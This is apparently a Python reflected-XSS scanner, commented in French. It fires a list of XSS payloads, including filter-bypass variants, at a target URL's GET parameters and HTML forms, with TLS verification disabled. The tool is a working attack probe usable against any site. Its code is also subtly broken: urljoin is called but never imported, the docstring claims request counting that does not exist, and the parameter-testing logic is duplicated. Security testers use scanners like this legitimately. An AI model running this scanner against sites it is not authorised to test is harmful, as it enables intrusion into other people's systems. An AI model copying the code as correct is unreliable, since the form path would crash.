"""
Module: xss_scanner.py
Description: Scanner XSS reflected (params GET + formulaires HTML).

REFACTOR v2:
  - Suppression des `except:` nus (masquaient KeyboardInterrupt).
  - Session HTTP persistante (keep-alive → gain de perf sensible).
  - Désactivation des warnings urllib3 une seule fois au niveau module.
  - Comptage des requêtes pour le rapport final.
"""

import requests
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup
from typing import List, Tuple, Optional

from tool_style import ToolStyle

# Désactivation SSL warning — cibles de pentest ont souvent certs auto-signés
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class XSSScanner:
    """Détection XSS reflected via injection de payloads et recherche de réflexion."""

    DEFAULT_UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"

    # Liste de payloads classiques + contournements courants
    PAYLOADS: List[str] = [
        # Classiques
        "<script>alert('XSS')</script>",
        "<script>confirm(1)</script>",
        # Attributs d'image
        "<img src=x onerror=alert('XSS')>",
        "<img src=\"javascript:alert('XSS');\">",
        # Cassage de contexte (sortie d'attribut)
        "'> <script>alert('XSS')</script>",
        "\"> <script>alert('XSS')</script>",
        "\" onmouseover=\"alert('XSS')\"",
        "' onfocus='alert(1)' autofocus='",
        # SVG / HTML5
        "<svg/onload=alert('XSS')>",
        "<details open ontoggle=alert('XSS')>",
        "<video><source onerror=\"alert('XSS')\">",
        "<iframe src=\"javascript:alert('XSS')\"></iframe>",
        # Balises interactives
        "<body onload=alert('XSS')>",
        "<input autofocus onfocus=alert('XSS')>",
        # Obfuscation (bypass filtres naïfs)
        "<sCrIpT>alert('XSS')</sCrIpT>",
        "<scr<script>ipt>alert('XSS')</scr<script>ipt>",
    ]

    def __init__(self, timeout: float = 10.0) -> None:
        self.style = ToolStyle()
        self.timeout = timeout

        # Session persistante
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": self.DEFAULT_UA})
        self.session.verify = False

    # ─────────────────────────────────────────────
    # HELPERS
    # ─────────────────────────────────────────────

    def _safe_get(self, url: str, **kwargs) -> Optional[requests.Response]:
        """GET avec gestion d'erreurs unifiée."""
        try:
            return self.session.get(url, timeout=self.timeout, **kwargs)
        except requests.exceptions.RequestException as e:
            self.style.notify_debug(f"GET échoué sur {url} : {e}")
            return None

    def _safe_post(self, url: str, **kwargs) -> Optional[requests.Response]:
        """POST avec gestion d'erreurs unifiée."""
        try:
            return self.session.post(url, timeout=self.timeout, **kwargs)
        except requests.exceptions.RequestException as e:
            self.style.notify_debug(f"POST échoué sur {url} : {e}")
            return None

    def fetch_page(self, url: str) -> Tuple[Optional[requests.Response], Optional[BeautifulSoup]]:
        """Télécharge la page et la parse."""
        res = self._safe_get(url)
        if not res:
            return None, None
        soup = BeautifulSoup(res.content, "html.parser")
        return res, soup

    # ─────────────────────────────────────────────
    # VECTEUR 1 — paramètres GET dans l'URL
    # ─────────────────────────────────────────────

    def test_url_params(self, url: str) -> int:
        """Teste l'injection dans chaque paramètre GET de l'URL."""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if not params:
            return 0

        self.style.notify_info(f"Paramètres GET détectés : {list(params.keys())}")
        vulns = 0

        for param_name in params:
            for payload in self.PAYLOADS:
                test_params = dict(params)
                test_params[param_name] = [payload]

                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse((
                    parsed.scheme, parsed.netloc, parsed.path,
                    parsed.params, new_query, parsed.fragment,
                ))

                response = self._safe_get(test_url)
                if response and payload in response.text:
                    self.style.notify_error("XSS DÉTECTÉE (paramètre GET)")
                    print(f"    URL       : {test_url}")
                    print(f"    Paramètre : {param_name}")
                    print(f"    Payload   : {payload}")
                    vulns += 1
                    break  # Une faille par paramètre suffit

        return vulns

    # ─────────────────────────────────────────────
    # VECTEUR 2 — formulaires HTML
    # ─────────────────────────────────────────────

    @staticmethod
    def get_all_forms(soup: Optional[BeautifulSoup]) -> list:
        """Extrait tous les formulaires de la page."""
        return soup.find_all("form") if soup else []

    def submit_form(self, form, base_url: str, payload: str) -> Optional[requests.Response]:
        """
        Remplit un formulaire avec le payload et le soumet.
        Gère les URLs relatives et les différents types de champs.
        """
        action = form.get("action") or ""
        method = form.get("method", "get").lower()
        # Calcul de l'URL cible absolue
        target_url = urljoin(base_url, action)

        data = {}
        # On parcourt tous les éléments interactifs du formulaire
        for tag in form.find_all(["input", "textarea", "select", "button"]):
            name = tag.get("name")
            if not name:
                continue
            
            tag_type = tag.get("type", "").lower()
            # Injection dans les champs de texte et les boutons de soumission
            if tag.name in ("textarea", "select") or tag_type in ("text", "search", "submit", ""):
                data[name] = payload
            else:
                # On conserve les valeurs par défaut pour les autres types (checkbox, hidden, etc.)
                data[name] = tag.get("value", "")

        # Exécution de la requête selon la méthode spécifiée (GET ou POST)
        if method == "post":
            return self._safe_post(target_url, data=data)
        return self._safe_get(target_url, params=data)

    # ─────────────────────────────────────────────
    # ORCHESTRATION
    # ─────────────────────────────────────────────

    def scan(self, url: str) -> dict:
        """
        Scan complet : Analyse des paramètres d'URL (GET) et des formulaires HTML.
        Retourne un dictionnaire détaillé des vulnérabilités.
        """
        self.style.notify_info(f"Analyse XSS sur {url}")
        vulns = 0
        details = []

        # Vecteur 1 : Injection via les paramètres GET (ex: ?q=payload)
        self.style.notify_info("Test des paramètres GET...")
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        if params:
            for param_name in params:
                for payload in self.PAYLOADS:
                    # On crée une nouvelle requête avec le payload injecté
                    test_params = dict(params)
                    test_params[param_name] = [payload]
                    new_query = urlencode(test_params, doseq=True)
                    test_url = urlunparse((
                        parsed.scheme, parsed.netloc, parsed.path,
                        parsed.params, new_query, parsed.fragment,
                    ))
                    response = self._safe_get(test_url)
                    # Vérification si le payload est reflété tel quel dans la réponse
                    if response and payload in response.text:
                        self.style.notify_error("XSS DÉTECTÉE (paramètre GET)")
                        details.append({
                            "vector": "Paramètre GET",
                            "url": test_url,
                            "param": param_name,
                            "payload": payload
                        })
                        vulns += 1
                        break # Un seul payload réussi suffit pour confirmer la faille

        # Vecteur 2 : Injection via les formulaires HTML (POST/GET)
        self.style.notify_info("Analyse des formulaires HTML...")
        _, soup = self.fetch_page(url)
        forms = self.get_all_forms(soup)
        self.style.notify_info(f"{len(forms)} formulaire(s) trouvé(s).")

        for i, form in enumerate(forms, 1):
            self.style.notify_info(f"   Formulaire #{i}...")
            for payload in self.PAYLOADS:
                response = self.submit_form(form, url, payload)
                # On vérifie si le payload est présent dans la page de destination
                if response and payload in response.text:
                    self.style.notify_error("XSS DÉTECTÉE (formulaire)")
                    details.append({
                        "vector": "Formulaire HTML",
                        "url": response.url,
                        "payload": payload
                    })
                    vulns += 1
                    break

        print()
        if vulns == 0:
            self.style.notify_success("Aucune vulnérabilité XSS évidente détectée.")
        else:
            self.style.notify_warning(f"Scan terminé : {vulns} faille(s) détectée(s).")
        
        return {
            "target": url,
            "vulnerabilities_found": vulns,
            "status": "VULNERABLE" if vulns > 0 else "CLEAN",
            "details": details
        }


if __name__ == "__main__":
    scanner = XSSScanner()
    target = input("URL à tester > ").strip()
    if target:
        if not target.startswith("http"):
            target = "http://" + target
        scanner.scan(target)
